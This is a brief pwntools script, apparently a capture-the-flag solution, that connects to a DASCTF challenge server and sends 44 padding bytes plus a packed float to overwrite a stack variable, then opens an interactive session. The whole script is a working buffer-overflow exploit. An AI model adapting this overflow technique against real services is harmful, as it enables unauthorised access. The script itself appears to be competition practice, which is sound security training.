from pwn import *
import struct
context(os = 'linux', arch = 'amd64', log_level = 'debug')
p = remote("623c38bf5260410e81acfaba.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="623c38bf5260410e81acfaba.tcp-ctf2.dasctf.com")
payload = flat(b'a' * 44, struct.pack('<f', 11.28125))
p.sendline(payload)
p.interactive()